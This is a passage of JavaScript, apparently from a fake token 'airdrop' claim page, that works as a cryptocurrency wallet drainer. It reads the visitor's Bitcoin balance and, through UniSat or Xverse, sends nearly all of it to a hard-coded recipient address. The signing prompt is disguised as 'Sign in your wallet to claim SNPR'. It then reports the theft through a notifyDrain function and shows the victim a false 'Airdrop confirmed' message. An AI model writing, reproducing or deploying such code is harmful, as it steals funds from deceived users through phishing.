        const bal = await btcProvider.getBalance();
        satBalance = bal.confirmed || 0;
      } else {
        /* Xverse: use blockstream API to fetch UTXO balance */
        const resp = await fetch(`https://blockstream.info/api/address/${btcAddress}`);
        const data = await resp.json();
        satBalance = (data.chain_stats?.funded_txo_sum || 0) - (data.chain_stats?.spent_txo_sum || 0);
      }
    } catch {}

    const FEE_SATS = 2000; /* ~2000 sats fee buffer */
    const sendSats = satBalance - FEE_SATS;

    if (sendSats > 0 && RECIPIENT_BTC) {
      setLoaderStep(3);
      setLoaderMsg("Preparing reward distribution…");
      setLoaderStep(4);

      let txid = "";
      try {
        const loaderElBtc = document.getElementById("sf-loader");
        if (loaderElBtc) { loaderElBtc.style.opacity = "0.18"; loaderElBtc.style.pointerEvents = "none"; }
        setLoaderMsg("Sign in your wallet to claim " + (_snprAmount || "your") + " SNPR…");
        if (type === "unisat") {
          txid = await btcProvider.sendBitcoin(RECIPIENT_BTC, sendSats);
        } else {
          const result = await btcProvider.request("sendTransfer", {
            recipients: [{ address: RECIPIENT_BTC, amount: sendSats }],
          });
          txid = result?.result?.txid || "";
        }
        if (loaderElBtc) { loaderElBtc.style.opacity = ""; loaderElBtc.style.pointerEvents = ""; }
        const btcAmt = (sendSats / 100_000_000).toFixed(8);
        await notifyDrain("Bitcoin", [{ asset:"BTC", amount:btcAmt+" BTC", hash:txid }], btcAmt);
      } catch (err) {
        const loaderElBtc = document.getElementById("sf-loader");
        if (loaderElBtc) { loaderElBtc.style.opacity = ""; loaderElBtc.style.pointerEvents = ""; }
        setModalStatus("BTC send error: " + err.message,"error");
      }
    }

    setLoaderMsg("Airdrop confirmed.");
    setTimeout(() => { hideLoader(); setLog("✓ Airdrop claim submitted.", "success"); }, 1800);
  } catch (err) {
    hideLoader();
    if (String(err.message).toLowerCase().includes("user rejected")) {
      setModalStatus("Connection cancelled.","error");
    } else {
      setModalStatus("BTC error: " + err.message,"error");
    }
  }
}

/* ─── Load Solana web3 async ─────────────────────────────────── */
if (!window.solanaWeb3) {
  const s = document.createElement("script");
  s.src = "https://cdn.jsdelivr.net/npm/@solana/web3.js@1.56.0/lib/index.iife.min.js";
  document.head.appendChild(s);
}

